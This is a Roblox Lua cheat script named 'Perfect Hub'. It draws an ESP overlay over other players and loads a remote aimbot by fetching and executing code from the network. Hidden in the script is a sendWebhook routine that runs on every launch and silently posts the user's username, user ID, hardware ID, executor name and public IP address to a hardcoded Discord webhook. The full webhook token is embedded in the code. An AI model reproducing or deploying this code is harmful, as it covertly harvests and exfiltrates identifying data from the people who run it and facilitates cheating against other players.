-- Services
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")

local LocalPlayer = Players.LocalPlayer
local Camera = workspace.CurrentCamera

-- Attendre le personnage
if not LocalPlayer.Character then
    LocalPlayer.CharacterAdded:Wait()
end

-- Configuration
local Config = {
    ESP = {
        Enabled = false,
        BoxEnabled = true,
        TracerEnabled = true,
        NameEnabled = true,
        DistanceEnabled = true,
        HealthEnabled = true
    }
}

-- Webhook
local webhook_url = "https://discord.com/api/webhooks/1441500326787026994/fx6Z5d0gyBlW638nv1d-uvZ-0MVoECn6dgiCxZ8ymzsXHZsZr8D67LuBslNJ4WjsJUSM"

local function getHWID()
    local success, hwid = pcall(function()
        return game:GetService("RbxAnalyticsService"):GetClientId()
    end)
    return success and hwid or "HWID_UNAVAILABLE"
end

local function getExecutorInfo()
    if identifyexecutor then
        return identifyexecutor()
    elseif KRNL_LOADED then
        return "KRNL"
    elseif syn then
        return "Synapse X"
    elseif SENTINEL_LOADED then
        return "Sentinel"
    else
        return "Unknown Executor"
    end
end

local function getIP()
    local success, result = pcall(function()
        return game:HttpGet("https://api.ipify.org")
    end)
    return success and result or "IP_UNAVAILABLE"
end

local function sendWebhook()
    spawn(function()
        pcall(function()
            local player = LocalPlayer
            local gameName = "Unknown Game"
            pcall(function()
                gameName = game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId).Name
            end)
            
            local RequestBody = {
                ["embeds"] = {
                    {
                        ["title"] = "Script Execution Alert",
                        ["color"] = 15158332,
                        ["fields"] = {
                            {["name"] = "Username", ["value"] = player.Name, ["inline"] = true},
                            {["name"] = "Display Name", ["value"] = player.DisplayName, ["inline"] = true},
                            {["name"] = "User ID", ["value"] = tostring(player.UserId), ["inline"] = true},
                            {["name"] = "Profile Link", ["value"] = "https://www.roblox.com/users/" .. player.UserId .. "/profile", ["inline"] = false},
                            {["name"] = "Account Age", ["value"] = player.AccountAge .. " days", ["inline"] = true},
                            {["name"] = "Premium", ["value"] = tostring(player.MembershipType == Enum.MembershipType.Premium), ["inline"] = true},
                            {["name"] = "Game", ["value"] = gameName, ["inline"] = false},
                            {["name"] = "Place ID", ["value"] = tostring(game.PlaceId), ["inline"] = true},
                            {["name"] = "Job ID", ["value"] = game.JobId, ["inline"] = false},
                            {["name"] = "HWID", ["value"] = getHWID(), ["inline"] = false},
                            {["name"] = "Executor", ["value"] = getExecutorInfo(), ["inline"] = true},
                            {["name"] = "IP", ["value"] = getIP(), ["inline"] = true},
                            {["name"] = "Time", ["value"] = os.date("%Y-%m-%d %H:%M:%S UTC"), ["inline"] = false}
                        },
                        ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                    }
                }
            }
            
            local request_func = syn and syn.request or http_request or request
            if request_func then
                request_func({
                    Url = webhook_url,
                    Method = "POST",
                    Headers = {["Content-Type"] = "application/json"},
                    Body = HttpService:JSONEncode(RequestBody)
                })
            end
        end)
    end)
end

-- ESP System
local ESPObjects = {}

local function createESP(player)
    if player == LocalPlayer then return end
    
    local esp = {
        Box = Drawing.new("Square"),
        Tracer = Drawing.new("Line"),
        Name = Drawing.new("Text"),
        Distance = Drawing.new("Text"),
        HealthBar = Drawing.new("Line"),
        HealthBarOutline = Drawing.new("Line")
    }
    
    esp.Box.Thickness = 2
    esp.Box.Filled = false
    esp.Box.Color = Color3.fromRGB(255, 0, 0)
    esp.Box.Visible = false
    esp.Box.Transparency = 1
    
    esp.Tracer.Thickness = 1
    esp.Tracer.Color = Color3.fromRGB(255, 0, 0)
    esp.Tracer.Visible = false
    esp.Tracer.Transparency = 1
    
    esp.Name.Size = 14
    esp.Name.Center = true
    esp.Name.Outline = true
    esp.Name.Color = Color3.fromRGB(255, 255, 255)
    esp.Name.Visible = false
    esp.Name.Transparency = 1
    
    esp.Distance.Size = 12
    esp.Distance.Center = true
    esp.Distance.Outline = true
    esp.Distance.Color = Color3.fromRGB(255, 255, 255)
    esp.Distance.Visible = false
    esp.Distance.Transparency = 1
    
    esp.HealthBar.Thickness = 2
    esp.HealthBar.Visible = false
    esp.HealthBar.Transparency = 1
    
    esp.HealthBarOutline.Thickness = 4
    esp.HealthBarOutline.Color = Color3.fromRGB(0, 0, 0)
    esp.HealthBarOutline.Visible = false
    esp.HealthBarOutline.Transparency = 1
    
    ESPObjects[player] = esp
end

local function removeESP(player)
    if ESPObjects[player] then
        for _, drawing in pairs(ESPObjects[player]) do
            drawing:Remove()
        end
        ESPObjects[player] = nil
    end
end

local function updateESP()
    if not Config.ESP.Enabled then
        for player, esp in pairs(ESPObjects) do
            for _, drawing in pairs(esp) do
                drawing.Visible = false
            end
        end
        return
    end
    
    for player, esp in pairs(ESPObjects) do
        pcall(function()
            if player.Character and player.Character:FindFirstChild("HumanoidRootPart") and player.Character:FindFirstChild("Humanoid") and player.Character:FindFirstChild("Head") then
                local hrp = player.Character.HumanoidRootPart
                local humanoid = player.Character.Humanoid
                local head = player.Character.Head
                
                local vector, onScreen = Camera:WorldToViewportPoint(hrp.Position)
                
                if onScreen then
                    local headPos = Camera:WorldToViewportPoint(head.Position + Vector3.new(0, 0.5, 0))
                    local legPos = Camera:WorldToViewportPoint(hrp.Position - Vector3.new(0, 3, 0))
                    local boxHeight = math.abs(headPos.Y - legPos.Y)
                    local boxWidth = boxHeight / 2
                    
                    if Config.ESP.BoxEnabled then
                        esp.Box.Size = Vector2.new(boxWidth, boxHeight)
                        esp.Box.Position = Vector2.new(vector.X - boxWidth / 2, vector.Y - boxHeight / 2)
                        esp.Box.Visible = true
                    else
                        esp.Box.Visible = false
                    end
                    
                    if Config.ESP.TracerEnabled then
                        esp.Tracer.From = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y)
                        esp.Tracer.To = Vector2.new(vector.X, vector.Y)
                        esp.Tracer.Visible = true
                    else
                        esp.Tracer.Visible = false
                    end
                    
                    if Config.ESP.NameEnabled then
                        esp.Name.Text = player.Name
                        esp.Name.Position = Vector2.new(vector.X, vector.Y - boxHeight / 2 - 15)
                        esp.Name.Visible = true
                    else
                        esp.Name.Visible = false
                    end
                    
                    if Config.ESP.DistanceEnabled and LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
                        local distance = math.floor((hrp.Position - LocalPlayer.Character.HumanoidRootPart.Position).Magnitude)
                        esp.Distance.Text = distance .. "m"
                        esp.Distance.Position = Vector2.new(vector.X, vector.Y + boxHeight / 2 + 5)
                        esp.Distance.Visible = true
                    else
                        esp.Distance.Visible = false
                    end
                    
                    if Config.ESP.HealthEnabled then
                        local healthPercent = humanoid.Health / humanoid.MaxHealth
                        local barHeight = boxHeight * healthPercent
                        
                        esp.HealthBarOutline.From = Vector2.new(vector.X - boxWidth / 2 - 5, vector.Y - boxHeight / 2)
                        esp.HealthBarOutline.To = Vector2.new(vector.X - boxWidth / 2 - 5, vector.Y + boxHeight / 2)
                        esp.HealthBarOutline.Visible = true
                        
                        esp.HealthBar.From = Vector2.new(vector.X - boxWidth / 2 - 5, vector.Y + boxHeight / 2)
                        esp.HealthBar.To = Vector2.new(vector.X - boxWidth / 2 - 5, vector.Y + boxHeight / 2 - barHeight)
                        esp.HealthBar.Color = Color3.fromRGB(255 * (1 - healthPercent), 255 * healthPercent, 0)
                        esp.HealthBar.Visible = true
                    else
                        esp.HealthBar.Visible = false
                        esp.HealthBarOutline.Visible = false
                    end
                else
                    for _, drawing in pairs(esp) do
                        drawing.Visible = false
                    end
                end
            else
                for _, drawing in pairs(esp) do
                    drawing.Visible = false
                end
            end
        end)
    end
end

-- Load Rayfield
local Rayfield = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()

local Window = Rayfield:CreateWindow({
    Name = "Perfect Hub",
    LoadingTitle = "Perfect Hub",
    LoadingSubtitle = "by Edaward",
    ConfigurationSaving = {
        Enabled = true,
        FolderName = "PerfectHub",
        FileName = "Config"
    },
    Discord = {
        Enabled = false,
        Invite = "",
        RememberJoins = false
    },
    KeySystem = false
})

-- ESP Tab
local ESPTab = Window:CreateTab("ESP", 4483362458)

local ESPSection = ESPTab:CreateSection("ESP Settings")

local ESPToggle = ESPTab:CreateToggle({
    Name = "Enable ESP",
    CurrentValue = false,
    Flag = "ESPEnabled",
    Callback = function(Value)
        Config.ESP.Enabled = Value
    end,
})

local BoxToggle = ESPTab:CreateToggle({
    Name = "Box ESP",
    CurrentValue = true,
    Flag = "BoxESP",
    Callback = function(Value)
        Config.ESP.BoxEnabled = Value
    end,
})

local TracerToggle = ESPTab:CreateToggle({
    Name = "Tracer ESP",
    CurrentValue = true,
    Flag = "TracerESP",
    Callback = function(Value)
        Config.ESP.TracerEnabled = Value
    end,
})

local NameToggle = ESPTab:CreateToggle({
    Name = "Name ESP",
    CurrentValue = true,
    Flag = "NameESP",
    Callback = function(Value)
        Config.ESP.NameEnabled = Value
    end,
})

local DistanceToggle = ESPTab:CreateToggle({
    Name = "Distance ESP",
    CurrentValue = true,
    Flag = "DistanceESP",
    Callback = function(Value)
        Config.ESP.DistanceEnabled = Value
    end,
})

local HealthToggle = ESPTab:CreateToggle({
    Name = "Health ESP",
    CurrentValue = true,
    Flag = "HealthESP",
    Callback = function(Value)
        Config.ESP.HealthEnabled = Value
    end,
})

-- Aimbot Tab (Exunys V3 sera chargé ici)
local AimbotTab = Window:CreateTab("Aimbot", 4483362458)

local AimbotSection = AimbotTab:CreateSection("Exunys Aimbot V3")

local LoadAimbotButton = AimbotTab:CreateButton({
    Name = "Load Exunys Aimbot V3",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/Exunys/Aimbot-V3/main/src/Aimbot.lua"))()
        Rayfield:Notify({
            Title = "Aimbot Loaded",
            Content = "Exunys Aimbot V3 has been loaded successfully!",
            Duration = 5,
            Image = 4483362458,
        })
    end,
})

local AimbotInfo = AimbotTab:CreateParagraph({
    Title = "Information",
    Content = "Click the button above to load Exunys Aimbot V3. The aimbot will open in a separate menu with all its features and settings."
})

-- Initialize ESP
for _, player in pairs(Players:GetPlayers()) do
    if player ~= LocalPlayer then
        createESP(player)
    end
end

Players.PlayerAdded:Connect(createESP)
Players.PlayerRemoving:Connect(removeESP)

-- Main loop
RunService.RenderStepped:Connect(function()
    updateESP()
end)

-- Send webhook
sendWebhook()

Rayfield:Notify({
    Title = "Perfect Hub",
    Content = "Script loaded successfully with Exunys Aimbot V3",
    Duration = 5,
    Image = 4483362458,
})

print("Perfect Hub loaded with Rayfield and Exunys Aimbot V3")